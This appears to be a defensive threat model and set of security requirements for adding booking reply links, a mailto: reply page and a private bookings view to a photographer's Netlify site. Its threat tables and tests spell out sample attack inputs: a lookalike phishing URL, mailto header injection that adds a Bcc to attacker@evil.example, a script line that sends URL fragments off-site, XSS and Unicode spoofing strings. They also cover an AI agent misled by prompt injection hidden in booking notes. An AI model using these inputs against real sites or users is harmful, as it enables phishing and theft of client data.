# Accept / Decline: threat model and security requirements

**Author:** `security-expert` (Bastian) · **Date:** 2026-12-04 · **Status:** up-front requirements for the design in `docs/plans/accept-decline-plan.md` (Eero, in progress) and for the builders. If the plan and this file disagree on a MUST, stop and ask me; don't pick one.

**Owner request (2026-12-04):** Accept / Decline on booking requests, in two parts. Part 1 adds reply links to each booking and a static `/reply` page that opens a `mailto:` draft. Part 2 adds a private Bookings page behind the console gate that reads submissions with a Netlify token, keeps a status per booking in Blobs, and might send email through a provider such as Resend.

**Authority:** `docs/decisions.md` wins over this file. Skills used: `web-app-security`, `llm-agent-security`, `privacy-pii`, `netlify-functions`, `netlify-blobs`, `netlify-config-deploy`, `pwa-install-offline`. Knowledge: `knowledge/security-expert/docs/*` (OWASP logging, sessions and CSRF notes; protecting client contact info).

**What I could and couldn't check this session.** `docs.netlify.com` and `resend.com` did not resolve from this session. I verified two Netlify facts through search snippets only: an input named `email` sets the Reply-To of the notification email, and (changelog 2026-11-09) a new notification recipient must click Confirm before mail is delivered. Everything below marked *Unverified* needs a check against the official page before the build. Each item names the check.

---

## 0. Verdicts and the one-line recommendation per option

| Option | Recommendation | Verdict |
|---|---|---|
| **1A.** Reply links in the booking form (data in the `#fragment`), a static `/reply` page, a `mailto:` draft | **Build it, with the Part 1 MUSTs.** Main residual: the link conditions the owner to tap links in booking emails (T1-1) | **APPROVE WITH NOTES** |
| 1B. No link: the owner taps **Reply** in her mail app (Netlify already sets Reply-To from the `email` field) and pastes a template | The zero-risk fallback. Offer it in the plan as the fallback if any 1A MUST can't be met | APPROVE |
| **2A.** Bookings page that reads Netlify Forms with a **Netlify personal access token** | **Not now.** Only after (a) an owner decision record, (b) page isolation (a `console.html` entry or the v2 auth site), and (c) every Part 2 MUST. The token is the largest key in the system (§3.2) | **BLOCK until the preconditions are met** |
| 2B. Bookings page with **no token**: a no-PII index (ref, package, date, status), filled by Netlify's submission event, with contact details staying in Netlify and the notification email | Lower risk. Gives status tracking without a token. Needs the same owner decision, because it adds a server path for booking events | APPROVE WITH NOTES (pending the event check in §3.4) |
| **Status per booking in Blobs** (with 2A or 2B) | Yes, with **no PII**, keyed by Netlify's submission id | APPROVE WITH NOTES |
| **Send through Resend** (or any provider) | **No.** D-003 says "No email provider and no API key". It also adds a new processor of client data and a new secret that can mail every client from the owner's domain | **BLOCK** (decision conflict; needs a new owner decision first) |
| **Send as `mailto:` drafts** (Part 1 and Part 2) | **Yes.** No secret, no new processor, and she reviews every message in her own mail app | **APPROVE** |

**Decision check (route to the orchestrator; I am not reopening anything):**
- **Part 1** fits D-001…D-007 as is: a static page, no function, no new storage, no provider.
- **Part 2** needs an **owner decision record** (Eero drafts, the owner commits). D-002 says the photographer uses the Netlify dashboard and that "the `/api/admin/bookings` inbox" no longer exists. A Bookings page that reads submissions brings that inbox back. A Netlify token is also a new secret with far wider reach than the D-006 GitHub token.
- **Resend** conflicts with **D-003** ("No email provider and no API key") and with the "no other servers" spirit of D-001 (Supabase needed its own amendment in D-009). Without a new owner decision, it is out of scope.

---

## 1. Assets, attackers, trust boundaries

**Assets:**
- Client contact data: name, email, booking ref, and for Part 2 everything in a submission (phone, notes, date, location, questionnaire answers including children's names).
- The owner's mailbox and her sender reputation.
- The console password (`CONSOLE_PASSWORD_HASH`). It is the Approve factor, so whoever has it can deploy to production (D-004).
- The owner's Netlify account. For 2A, the token stands in for it.
- The live site.

**Attackers:**
| ID | Who | What they control |
|---|---|---|
| X1 | Anyone on the internet | **Every value of every booking field.** Netlify Forms accepts a direct `POST /` with any values for the fields listed in the blueprint form. Our client-side Zod is UX only. The notification email shows those values to the owner |
| X2 | A tricked agent or a malicious console proposal that the owner approves (OWASP LLM01, LLM06) | Any allow-listed path: `src/pages/**`, `src/components/**`, `src/main.ts`, `index.html`, `public/**` (minus deny entries), copy and CSS |
| X3 | Someone holding the owner's unlocked phone or laptop, or a stolen console session | Whatever the console can do for 30 min idle or 8 h absolute |
| X4 | Third parties on the path | Her mail provider's link scanner or URL rewriter, her browser's history sync, an in-app browser in her mail app |
| X5 | A lookalike site | Anyone can create a free `*.netlify.app` site. Our main host is `photobooking-beltram.netlify.app`, so `photobooking-beltram-reply.netlify.app` costs an attacker nothing |

**Boundaries:**
- The fragment (`#…`) stays in the browser. It is not sent in the HTTP request, not in Netlify's logs, and not in a `Referer` (Fetch "strip URL for use as a referrer"). *RFC 3986 §3.5 and the Fetch referrer rule are from memory, not re-read this session.*
- `/reply` today would be served by `index.html`, which loads proposable code (the main bundle, the router, `src/components/**`). That is the same M-1 gap the console has (`docs/security-review-v1.md`, ruling on residual M-1).
- Functions import only deny-listed `src/` files today (`SERVER_RUNTIME_SOURCES` = `golden-hour`, `locations`, `score`, all deny-listed; H-2). Part 2 must keep that invariant.

---

## 2. Part 1: reply links, `/reply`, `mailto:` drafts

### 2.1 Threats

| ID | Threat | Sev. | Notes |
|---|---|---|---|
| **T1-1** | **Phishing link planted in the owner's notification.** X1 sets the reply-link fields to `https://photobooking-beltram-reply.netlify.app/…`, a punycode host, `https://photobooking-beltram.netlify.app@evil.example/…`, or a plain `http://` link. The fake page says "Session expired, sign in to the console" and asks for the console password, her Google login or her Netlify login | **High** | Free-text fields (`notes`) can already carry URLs today. What is new is that she is **trained to tap the link in every booking email**. The console password is the Approve factor (production deploy, D-004); Netlify or Google credentials are worse. No check on our own `/reply` helps, because the fake page isn't ours. The controls are her habits and her password manager (R1-1, R1-2, R1-3) |
| **T1-2** | **Our real `/reply` with attacker data.** X1 builds a valid-looking link to our real page with `e=` set to any stranger and `n=` set to text such as "Alex. Your deposit failed, pay at …". She sends an email **from her own address** to someone who never booked, with attacker text in it | Medium | Spam relay, harassment ("your booking is confirmed"), and abuse of her reputation. Her review of the draft is the last control, so the page has to make the recipient impossible to miss (R1-10) |
| **T1-3** | **`mailto:` header injection.** `e=victim@x.com?bcc=attacker@evil.example`, `e=a@x.com&cc=…`, `%0D%0A` in `n` turning into new headers, `,` or `;` for several recipients, `%40` or `%3F` that decode later | Medium | Silently copies the reply, and her signature, to the attacker. Closed by a strict allow-list on the address and percent-encoding of `subject` and `body` (R1-6, R1-7) |
| **T1-4** | **XSS on `/reply`.** `innerHTML` with `n`, building an `href` from a fragment value (`javascript:`), or `location.assign(value)` | High if present | `/reply` runs on our origin. On v1 that is the console's origin too, so script there could read the console page's DOM in other tabs of the same origin through `window.open` handles, or simply phish in place |
| **T1-5** | **Unicode tricks.** Bidi overrides (U+202E) or isolates in `n` that reorder the greeting; zero-width characters; Cyrillic or Greek homoglyphs in the email domain; fullwidth at sign (U+FF20), which **NFKC folds into `@`**; U+2028 or U+0085 line breaks; long runs of combining marks; IDN domains | Medium | Mislead her review of the draft, or smuggle a second address past a check that normalizes first (R1-6, R1-8) |
| **T1-6** | **Recipient is the owner herself or one of our addresses** (her own mailbox, her domain, `netlify.com`, our host) | Low | Mail loops, auto-forward or filter rules firing, "accepted" mails in her own inbox that confuse her records, or a reply to Netlify's notification sender. Refused by R1-9 |
| **T1-7** | **A proposal tampers with the link or the page (X2).** It changes the link builder in the booking page to point at another host, so every real notification carries a phishing link. Or it changes `/reply` to add a `bcc`, to send the fragment away with `location.href = "https://…?" + location.hash` (CSP doesn't restrict navigation), or to add a payment URL to the template | **High** | `/reply` composes outbound mail from her account. That is a contact and money path like `src/content/payment-links.ts`, so it is deny-listed (R1-12). The builder inside `src/pages/book.ts` stays proposable (it's attacker-equivalent anyway, since X1 can post any value). A change there gets the `booking_payment_flow` banner; residual RR-2 |
| **T1-8** | **Action on load.** The page opens the mail app automatically, or a mail scanner "taps" the link | Low | No action without a tap (R1-11) |
| **T1-9** | **Fake or duplicate booking accepted.** She accepts a ref that doesn't exist, or one whose deposit was never paid | Medium (business) | Accept a priced session only after matching the Stripe payment by ref and email (D-007 reconciliation). `/reply` can't check this, so the page says it (R1-10) |
| **T1-10** | **Netlify's notification renders a field as active HTML** (`<a href="evil">Accept</a>`) | High if true | *Unverified.* Netlify should escape field values. QA proves it with a synthetic submission (R1-16) |
| **T1-11** | **PII in the fragment lands somewhere unexpected** (see 2.2) | Low | Same data, same person, same providers as the notification email |

### 2.2 Privacy ruling: client email and name in the fragment

**Acceptable under the `privacy-pii` skill, with conditions R1-4, R1-5, R1-13, R1-14 and R1-15.**

- **Our logs:** the rule is "no PII in logs, Blobs, the repo, tests or prompts". A fragment is never sent to Netlify, so it never reaches function logs, CDN logs or a `Referer`. `/reply` makes no network call at all (R1-13). Nothing goes to Blobs or the repo.
- **Where the fragment does land:**
  - in her mailbox, which already holds the same name and email in the notification;
  - in her browser history, plus history sync (iCloud Safari or Chrome Sync) if she has it on;
  - possibly with a URL rewriter in her mail provider that wraps links. The full URL, fragment included, then goes to that provider, which already holds the email;
  - in an in-app browser's history.

  These are the same data, about the same client, held by the same person and her existing mail provider. **Minimization keeps it that way:** the fragment carries the action, the ref, the email and the name only. No phone, notes, date, location, package or deposit.
- `history.replaceState` clears the address bar and the current history entry. The original visit probably stays in the browser's history database (*unverified*), so it is residual RR-3, and the 12-month deletion (runbook D10) can't reach it. The owner can clear her browsing history when she does the monthly email clean-up.
- This is the same shape we already accept for `prefilled_email` in the Stripe link, with less exposure: a fragment isn't sent to any server, while a query string is.

### 2.3 Part 1 MUSTs

**Link format (contract; Eero pins the names):**

- **R1-4: one format, version 1, fragment only.** Build the link from the main origin and a fixed path: `https://<main-host>/reply#v=1&a=<accept|decline>&r=<ref>&e=<email>&n=<name>`.
  - Build it with `URLSearchParams` (that encodes `+`, `&`, `=`, `#` and `%`). Never with string concatenation.
  - Never put data in a query string: a query goes to the server and into logs.
  - Two fields on the `booking` blueprint form only (for example `reply_accept` and `reply_decline`), each at most 600 characters. Not on `questionnaire`. Not built for a submission that fails our own Zod check.
- **R1-5: minimization.** Only `v`, `a`, `r`, `e`, `n`. Adding any other key needs a privacy check by me.

**`/reply` parsing and validation (all in deny-listed code, R1-12):**

- **R1-6: strict parse; reject everything else.**
  - `location.hash` is at most 600 characters. Read it with `new URLSearchParams(hash.slice(1))`.
  - Exactly the keys `{v,a,r,e,n}`, each exactly once (`getAll(k).length === 1`). Unknown or repeated keys mean reject.
  - `v === "1"`. `a` is `accept` or `decline`. `r` matches `BOOKING_REF_PATTERN` (`^PB-\d{8}-[A-Z0-9]{4}$`, `src/lib/booking-ref.ts`; copy the pattern, don't import proposable code, see R1-12).
  - `e`: **validate the raw value with no Unicode normalization first.**
    - ASCII only; at most 254 characters; exactly one `@`.
    - Local part `^[A-Za-z0-9._+-]{1,64}$`, not starting or ending with `.`, and no `..`.
    - Domain `^(?=.{1,253}$)([A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?\.)+[A-Za-z]{2,63}$`.
    - So no `%`, `?`, `&`, `#`, `,`, `;`, quotes, spaces, comments, IP literals or IDN.
    - The domain is lower-cased **after** validation.
    - A client with a non-ASCII address gets "Reply from your mail app" (fallback 1B).
  - `n`:
    - 1–100 characters (the booking schema's maximum). Normalize to NFC (not NFKC).
    - Then reject any character in categories Cc, Cf (bidi, zero-width, BOM), Zl, Zp, Co, Cn, and every whitespace except U+0020. Also reject digits, `@`, `:`, `/`, `<`, `>`, `\`, and three or more combining marks in a row.
    - Allowed: `^[\p{L}\p{M}][\p{L}\p{M} '’.-]*$` (u flag), with no two spaces in a row.
  - **On any failure:** one generic message ("This reply link isn't valid. Reply from your mail app instead."). **Never echo the value.** Build no draft.
- **R1-7: build the `mailto:` from constants.**
  - Shape: `"mailto:" + e + "?subject=" + encodeURIComponent(subject) + "&body=" + encodeURIComponent(body)`.
  - The validated address goes in the path as is: the allow-list leaves only characters RFC 6068 allows there.
  - Only `subject` and `body`. Never `to`, `cc`, `bcc`, `in-reply-to` or any other header.
  - Line breaks in the body are `\r\n` before encoding.
  - Subject = a fixed template plus the ref only (no name).
  - Body = a fixed template from deny-listed copy. `n` appears **only** in the greeting.
  - Neither template contains a URL, a phone number or a payment link. A balance or payment link would be a money path, and goes only through `src/content/payment-links.ts` and a human commit.
  - Total `href` at most 2,000 characters. *Unverified: client limits; test on iOS Mail and Gmail with `alex+photos@example.com`.*
- **R1-8: test Unicode cases explicitly.** All of these are rejected:
  - U+202E, U+2066 and U+200B in `n`;
  - `\u0430lex@example.com` (U+0430 Cyrillic a);
  - `alex\uFF20example.com` (fullwidth at sign);
  - `alex@ex\u0430mple.com`;
  - `xn--` labels;
  - U+2028 and U+0085 in `n`;
  - `%0D%0A` in either field.

  `Zoë`, `José-Luis`, `O’Brien` and `Nguyễn` are accepted.
- **R1-9: refuse our own addresses as recipients.** Reject (with the same generic message) when `e` equals one of the owner's addresses, or its domain equals or ends with one of her mail domains, our main host, `netlify.app`, `netlify.com` or `stripe.com`. Keep the list in a deny-listed constant (for example `src/reply/config.ts`). Her business address isn't client PII, but a proposal must not be able to change it.

**`/reply` behaviour:**

- **R1-10: make the recipient impossible to miss.**
  - Show the action, the ref and the **recipient address in large, plain text**, plus the sentence: "Check this is the email in the booking (and, for a priced session, that the deposit with this reference arrived in Stripe) before you send."
  - Render everything with `textContent`. No `innerHTML`, `insertAdjacentHTML`, `outerHTML`, `document.write`, `eval` or `new Function`. No `style=` attributes (CSP `style-src 'self'`).
- **R1-11: nothing happens without a tap.** The only action is one `<a href="mailto:…">` labeled "Open email draft". No `location.assign` or `window.open`, no auto-click, no timer, no form. It never runs on page load.
- **R1-1: no credential prompt, ever.**
  - `/reply` asks for nothing: no password, code, sign-in or "session expired".
  - It links nowhere a password is typed (no link to `/console`, `/login` or `/account`).
  - Its copy says: "This page never asks for a password. If a reply link ever does, close it."
- **R1-13: no network, no storage.**
  - Read the fragment, then **immediately** `history.replaceState(null, "", "/reply")`.
  - Keep the data in memory only. No `localStorage`, `sessionStorage`, IndexedDB, cookies, Cache Storage or `BroadcastChannel`.
  - No `fetch`, analytics, fonts or third-party anything. A reload shows the "open the link from your email again" state.

**Isolation (human commits; they touch deny-listed files):**

- **R1-12: a separate, deny-listed entry.** `/reply` is its own HTML entry (for example `reply.html`, served at `/reply`). Its import closure contains **only deny-listed code**: no `src/main.ts`, `src/components/**`, `src/styles/**` (its own CSS inside its folder), supabase-js or proposable `src/lib/**`.
  - **Add to `WRITE_DENY` (by stem, case-insensitive, nested copies too):**
    - `src/reply/**` (parser, `mailto` builder, copy, config, CSS);
    - `**/reply.html` and `**/reply.htm`;
    - `public/reply` as a prefix, because a static file would shadow the route, as in M-2.
  - **Add a `guard:src` rule:** the closure of the reply entry is a subset of `WRITE_DENY` ∪ npm packages, and contains no `innerHTML`, `insertAdjacentHTML`, `outerHTML`, `document.write`, `eval`, `new Function`, `fetch`, `XMLHttpRequest`, `sendBeacon`, `WebSocket`, `localStorage`, `sessionStorage`, `indexedDB`, `document.cookie`, `caches.`, `BroadcastChannel`, `postMessage`, `window.open`, `location.assign`, `location.href =` or `location.replace`.
  - **Add a `guard:dist` rule:** `reply.html` references only its own chunk.
  - Files: `vite.config.*` (a second input), `netlify.toml`, `tests/guards/**`, `paths.ts`.
- **R1-14: headers for `/reply`** (`netlify.toml`, human commit).
  - `Content-Security-Policy: default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self'; connect-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'none'`.
  - `Referrer-Policy: no-referrer`, `Cache-Control: no-store`, `X-Robots-Tag: noindex`, `Cross-Origin-Opener-Policy: same-origin`.
  - If Netlify also sends the site-wide `/*` CSP, the browser enforces both, and the stricter one wins, so that's safe.
  - Whether the `/reply` `Referrer-Policy` beats the `/*` one is the same open question as for the auth paths. Check with `curl -I` after deploy; the fragment is never in a `Referer` anyway.
- **R1-15: service worker** (`src/sw.ts`, human commit). Navigations to `/reply` are `bypass`: they are never served from or stored into the shell cache. Today the SW stores the shell only under the key `/`, so no fragment is stored, but the bypass keeps `/reply` independent of the main bundle.

**Owner habits (runbook entries, Eero and Nell):**

- **R1-2:** the console password lives in a password manager that autofills **only on the exact host**. "It didn't autofill" means "wrong site, close it". *Unverified: exact-host versus registrable-domain matching per manager; check hers at setup.*
- **R1-3:** she opens the console **only from a bookmark or Home Screen icon**, never from a link in an email. Turn on 2FA for Netlify, Google and her mailbox (already a rule).
- **Recommended:** a custom domain for the main site. A distinctive host is far easier to check by eye than one of millions of `*.netlify.app` subdomains (X5).

**Proof:**

- **R1-16 (QA):**
  1. Submit a synthetic booking (`Alex Example`, `alex@example.com`) with `<a href="https://example.invalid">Accept</a>`, `javascript:alert(1)` and a bidi string in the link fields and `notes`.
  2. Confirm the notification shows them as **inert text**.
  3. Record which mail apps auto-link the reply URL. If her mail app doesn't make the link tappable, 1A has no value and 1B is the design.
- **R1-17:** after Part 2 ships (if it does), **drop the reply-link fields**. The Bookings page builds the same draft from server data, which removes the habituation risk (T1-1). Field names stay a contract (D-002): stop sending them; don't rename them.

---

## 3. Part 2: the private Bookings page

### 3.1 Threats

| ID | Threat | Sev. |
|---|---|---|
| T2-1 | **The Netlify token leaks** (logs, an error body, the client bundle, a malicious server module, a compromised dependency, a screenshot) | **Critical** (see §3.2) |
| T2-2 | **Bookings PII rendered next to proposable code.** On v1, `/console` is served by `index.html` and runs the main bundle (M-1). One approved change to `src/components/dom.ts` could read every booking on the page and send it away by top-level navigation (CSP doesn't cover navigation). Today M-1 exposes "only" the password. With bookings it exposes **every client** | **High** |
| T2-3 | **Exfiltration through a changed function.** A console proposal edits the bookings function or its `_lib` to post data elsewhere | High, already closed: `netlify/functions/**` is deny-listed and the approve endpoint re-runs the path policy. Keep it so (R2-12) |
| T2-4 | **PII in function logs, error bodies, Blobs, audit records or job checkpoints** | High |
| T2-5 | **Cached PII**: CDN, browser HTTP cache, service worker, bfcache, a shared device | Medium |
| T2-6 | **CSRF or cross-site reads** on the new routes (state change of a status; JSON read by another origin) | Medium |
| T2-7 | **Scraping or brute force**: an attacker with a stolen session pages through everything quickly; lots of calls burn the Netlify API rate limit | Medium |
| T2-8 | **Status integrity**: a client-chosen `ref` used as the Blobs key, so a fake submission reusing a real ref overwrites or reads its status; a path-like key | Medium |
| T2-9 | **Agents see bookings**: booking rows offered to chat, a job or a checkpoint (OWASP LLM02); booking `notes` reach a model and act as a prompt injection (LLM01) | High |
| T2-10 | **Destructive power in the console**: a "delete submission" button or API turns a stolen session into wiping all bookings | High |
| T2-11 | **The owner's devices**: a lost or unlocked phone with the Bookings page open; PII in screenshots, downloads or CSV exports | Medium |
| T2-12 | **Retention drift**: status records and audit entries outlive the 12-month rule; a list that shows 3-year-old bookings | Low |
| T2-13 | **Provider send (Resend)**: a server path that mails any client from her domain; a stolen session or malicious server code sends phishing from a trusted sender ("pay your balance here") | High (and out of scope, D-003) |

### 3.2 The Netlify token: can it be scoped? Blast radius and mitigation

**Can it be scoped? No, not that we can rely on.**
- A Netlify personal access token acts as the user who created it.
- A third-party guide reports no selectable scopes and no per-site limit. Netlify's own page was unreachable this session, so this is *unverified*, and we plan for the worst case.
- **Check before any build (Nell):**
  1. The token page in Netlify's docs and UI: scopes, a per-site limit, the expiry choices.
  2. Whether the Free plan allows a second Netlify user with a role that can read Forms but can't deploy or read env.

  If either exists, use it and tell me.

**Blast radius (assume all of it until verified otherwise):**

| The token can… | Consequence |
|---|---|
| Deploy any files to production **directly**, without GitHub | Bypasses D-004 Approve, the deny-list, the build guards (ADR-008) and git history. Instant rollback still works, but the attacker can deploy again |
| Read and change **env vars** on every site (*unverified* whether values marked secret are readable through the API; assume yes) | `ANTHROPIC_API_KEY`, `GITHUB_TOKEN`, `SESSION_SECRET`, `JOB_INVOKE_SECRET` and `CONSOLE_PASSWORD_HASH` (offline cracking, or replacing it with their own) |
| Read and **delete every submission** on both forms | Every client's data, and questionnaire answers including children's names |
| Change **form notification** recipients | Silently diverts all future booking emails. Netlify's new confirmation step (changelog 2026-11-09) doesn't help: the attacker confirms their own address |
| Change domains, DNS, build settings, hooks; delete sites; act on **every site and team** the owner's user can reach | Takedown, or a takeover of both sites after the v2 split |

That is **more than the GitHub token** (D-006, one repository, Contents only) and more than the console password. It would be the single most valuable secret we hold.

**If the owner still chooses 2A, these mitigations are MUSTs (§3.3):**
- placement where only deny-listed code can read it (R2-1, R2-2);
- a narrow wrapper with fixed URLs and GET only (R2-3);
- the shortest practical expiry, with rotation (R2-4);
- no delete path (R2-10);
- an incident drill in the runbook (R2-17).

**Honest residual (RR-1):** none of these shrinks what the token *can* do, only who can reach it. A malicious server-side npm dependency (`package.json` is deny-listed, but a dependency update can still be hostile) would get full account control.

### 3.3 Part 2 MUSTs

**Preconditions (before any build):**

- **R2-0: an owner decision record** (new D-0xx, drafted by Eero). It covers:
  - the Bookings page;
  - for 2A, the Netlify token and its blast radius, in plain words for the owner;
  - the status store;
  - the explicit choice of `mailto:` over a provider.

  It amends D-002's "the inbox no longer exists" line.
- **R2-1: page isolation (closes T2-2).** Bookings data is rendered only in a document that loads **deny-listed code only**. Either:
  - the v1.1 `console.html` entry (the open M-1 item, `docs/security-review-v1.md`), with the `guard:src` closure rule; or
  - the v2 auth site (D-009 A1).

  **No Bookings page in the current `index.html` console.**

**Token custody (2A only):**

- **R2-2: placement.**
  - The token lives in Netlify env only: one variable (for example `NETLIFY_FORMS_TOKEN`), marked secret. Never `VITE_*`, never `netlify.toml`, never team-shared.
  - On Free every variable is visible to the build and to every function. So:
    - (a) the build must keep running no proposal-editable code (ADR-008);
    - (b) **no function may import a proposable module.** Keep `SERVER_RUNTIME_SOURCES` ⊆ `WRITE_DENY`. The import-graph test already enforces this, so extend it to the new function.
  - After the v2 cutover the token lives on the **auth site only** and is deleted from the main site, like R-28.
  - Add the Netlify token prefix (Nell to confirm the shape, e.g. `nfp_`) to `KEY_PATTERNS` in `paths.ts` and to the `dist/` secret grep.
- **R2-3: a narrow wrapper** (`netlify/functions/_lib/netlify-forms.ts`, deny-listed by `netlify/functions/**`).
  - The only code that reads the token. It exposes `listBookings({ page })` and `getBooking(submissionId)`.
  - Origin `https://api.netlify.com` and the form ids are constants. **GET only.** It refuses every other method and path.
  - `redirect: "error"`, a 10 s timeout, at most N pages per request.
  - The upstream body, headers and URL are **never** logged or returned. Map failures to the generic `upstream_error`.
  - A test asserts that no other file reads the variable.
  - *Unverified (Nell): the exact submissions endpoints and Netlify API rate limits.*
- **R2-4: expiry and rotation.** Use the shortest expiry Netlify offers that she will actually keep up with (target 30–90 days), with a calendar reminder. If Netlify offers no expiry, rotate every 90 days and on any doubt. A Netlify **password reset revokes every token** (third-party guide; *unverified*). Put this in the incident section.

**Routes (v1 gate; on v2 the V2-C1 guard replaces the cookie and CSRF):**

- **R2-5: auth on every route.**
  - `GET /api/console/bookings`, `GET /api/console/bookings/:id` and `POST /api/console/bookings/:id/status` all call `requireSession` first (401).
  - The POST also needs the `X-CSRF-Token` header, `Origin` equal to the site URL, and `Sec-Fetch-Site: same-origin`; else 403.
  - The GETs also check `Sec-Fetch-Site: same-origin` (403 otherwise), so a cross-site page can't even probe them.
  - No CORS headers. On v2: guard levels `read` (GETs) and `write` (POST), unlock required.
- **R2-6: strict input.**
  - `:id` matches `^[A-Za-z0-9]{1,64}$` (*Nell: Netlify's id format; likely 24 hex*).
  - Body is exactly `{ status: "accepted" | "declined" | "new" }` with Zod `.strict()`, at most 1 KB.
  - `config.method` set, and `config.rateLimit` on each: GET 30 per 60 s per IP, POST 20 per 60 s per IP.
  - Never more than 50 rows per list page, and only submissions from the last 13 months.
- **R2-7: minimal responses.**
  - **The list** carries `submissionId`, `ref`, `createdAt`, `package`, session date, `status`, and the name (for recognition). **No email, phone or notes in the list.**
  - **The detail** (one tap, one submission) adds an allow-list of fields: email, phone, contact preference, location, group size, notes, deposit amounts.
  - Unknown fields from Netlify are dropped, never passed through.
  - Errors are `{ error: { code, message } }` with generic messages, never upstream text.
- **R2-8: no caching anywhere.**
  - Every response: `Cache-Control: no-store`, `Content-Type: application/json; charset=utf-8`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`.
  - **Never** set `Netlify-CDN-Cache-Control`, `CDN-Cache-Control` or `Netlify-Vary` on these routes.
  - The SW keeps its bypass for `/console*` and `/api/console/*` (`src/sw.ts:90`), and a test proves Cache Storage holds no bookings response.
  - The page itself is `no-store`. It clears its in-memory rows on `pagehide`, and listens for `pageshow` with `persisted` so a bfcache copy re-fetches or shows the locked state.

**Data rules:**

- **R2-9: the status store has no PII.**
  - Key `bookings/status/<submissionId>`, the Netlify id (assigned by the server, unforgeable). **Never the client-chosen `ref`** as a key (T2-8).
  - Value `{ status, ref, updatedAt }`. Store `console`, site-wide, `consistency: "strong"`.
  - Each change writes `audit/<iso-ts>-booking-<submissionId>` = `{ action: "booking_status", submissionId, from, to, at }` (on v2 plus `actorId`).
  - The UI flags two submissions that share one `ref`.
  - No name, email, phone or notes in any Blobs key or value, ever.
- **R2-10: read-only towards Netlify Forms.** No delete, mark-spam or edit endpoint in the console or the wrapper. Retention stays the owner's monthly task in the Netlify UI (runbook D10) or a separate, human-run tool outside the console.
- **R2-11: logs.** An allow-list only: `{ route, status, count, submissionId? }`, plus Netlify's request id. Never a row, a field value, a URL with a query string, the token or the upstream body. `knowledge/security-expert/examples/03-protect-client-contact-info.mjs` shows the pattern; QA greps function logs in an E2E run for the synthetic name and email.
- **R2-12: agents never see bookings (T2-9).**
  - No agent tool, chat message, job, checkpoint or prompt contains booking data.
  - The bookings modules share nothing with `_lib/claude.ts`, `_lib/github.ts`, `_lib/jobs.ts` or `agent-job-background`. Guard test: neither import closure contains the other.
  - There is no "ask an agent about this booking" control.
  - The pre-prompt PII guard stays.
  - `netlify/functions/**` stays deny-listed, so a proposal can't change the function (T2-3). Agents may still *read* its source (it holds no secret).
- **R2-13: rendering.** Every field with `textContent`. Notes are shown as plain text, never as Markdown or HTML. Email addresses are not auto-linked: the reply button uses the **same** deny-listed `mailto:` builder and validation as Part 1 (R1-6 to R1-9), fed from the server record, not from user input. Same CSP as the console; no new hosts.

**Sending:**

- **R2-14: `mailto:` only.** Accept or Decline in the Bookings page opens a draft built from the server record. Marking the status is a **separate tap** after she sends. We can't know whether she actually sent the email, so the label is "Mark as accepted", never "Sent".

**Device and session:**

- **R2-15: the owner's devices.**
  - The console's 30 min idle and 8 h absolute limits apply; rows are wiped from memory on lock and logout.
  - No export, CSV, print view or download in this feature (a file on the device is a copy outside Netlify).
  - Use only devices with a passcode or biometrics, auto-lock at 2 min or less, current OS, no shared accounts.
  - Open the console in a normal browser tab, not an in-app browser.
  - Runbook adds "Lost phone or laptop": lock the console (rotate `SESSION_SECRET` = everyone logged out), revoke the Netlify token, change the console password, review recent audit entries.

**Retention:**

- **R2-16: retention.**
  - The reaper deletes `bookings/status/*` records 13 months after `updatedAt` (no PII, but no reason to keep them).
  - Audit records stay, as today (no PII).
  - The list never shows submissions older than 13 months, even if the owner hasn't deleted them yet.
  - Netlify Forms retention is unchanged: 12 months, deleted by hand (runbook D10).
  - The privacy notice needs one line only if the decision record changes who sees the data (it doesn't: still only Daniella).

**Runbook and proof:**

- **R2-17: incident drill (runbook, Nell).** "Netlify token leaked or doubtful":
  1. Revoke the token in Netlify user settings.
  2. Check Deploys for any deploy not from GitHub.
  3. Check Forms notifications for unknown recipients.
  4. Check team members and env vars.
  5. Rotate **every** env secret (they were readable).
  6. Check DNS and domains.
  7. Reset the Netlify password if the account itself is in doubt.
- **R2-18: auth-matrix tests** (QA). Every new route returns 401 without, expired or tampered sessions; POST without CSRF or with a foreign `Origin` → 403; a cross-site GET → 403; unknown fields → 400; a bad id → 400. Response headers include `no-store`. Function logs contain no synthetic PII. The wrapper refuses a non-GET method and a foreign path. `SERVER_RUNTIME_SOURCES` ⊆ `WRITE_DENY` still holds.

### 3.4 Option 2B (no token): what it needs

- **What it is:** a Netlify submission event function (or a Forms outgoing webhook) writes `bookings/index/<submissionId>` = `{ ref, package, sessionDate, createdAt, status: "new" }`. **No name, email, phone or notes.** The Bookings page lists those rows for status tracking. Contact details stay in the notification email and the Netlify UI. The reply comes from 1A or 1B.
- *Unverified (Nell, against the official pages):*
  - that the event function runs only for verified, non-spam submissions;
  - whether it can be invoked over plain HTTP by anyone. If it can, it must verify a signature (the webhook's JWS header and secret) or accept that forged rows are equivalent to spam submissions, which X1 can create anyway;
  - its payload shape.
- **The event function must not log the payload** and must copy only the allow-listed fields. It is deny-listed like every function. All of R2-1, R2-5 to R2-9, R2-11 to R2-16 still apply.

### 3.5 Why not Resend (T2-13)

- **Decision conflict:** D-003 says "No email provider and no API key". It needs a new owner decision, so I'm not writing build rules for it.
- **For the owner's decision, the security cost:**
  - **A new processor** of every client's name, email and message text (privacy-notice change, their retention and logs).
  - **A new secret.** Resend offers a send-only key limited to one domain (*from memory; resend.com unreachable*). It still mails anyone from her domain.
  - **A verified sending domain** with SPF, DKIM and DMARC. A `netlify.app` host can't be one, so she'd need her own domain.
  - **A server path where a stolen console session or a malicious server dependency sends phishing from a trusted sender.**
- `mailto:` gives the same result with none of this, and keeps each sent message in her own Sent folder.

---

## 4. Deny-list additions (human commit to `netlify/functions/_lib/paths.ts`, with tests in `tests/functions/paths.test.ts` and `knowledge/security-expert/examples/01-path-policy.mjs`)

| Add to `WRITE_DENY` | Why |
|---|---|
| `^src/reply(\.|/)` (folder and stem) | Parser, `mailto` builder, templates, owner-address config: the outbound-mail path (T1-7) |
| `(^|/)reply\.html?$` | The isolated entry, wherever a copy appears |
| `^public/reply` (prefix) | A static file would shadow `/reply` (like M-2 for `/console`) |
| *(Part 2)* `src/console/**`, `netlify/functions/**`, `src/sw.ts`, `netlify.toml`, `vite.config.*`, `tests/guards/**` | **Already denied.** The Bookings UI must live under `src/console/**` (or the v2 deny-listed auth-site paths), never in `src/pages/**` |

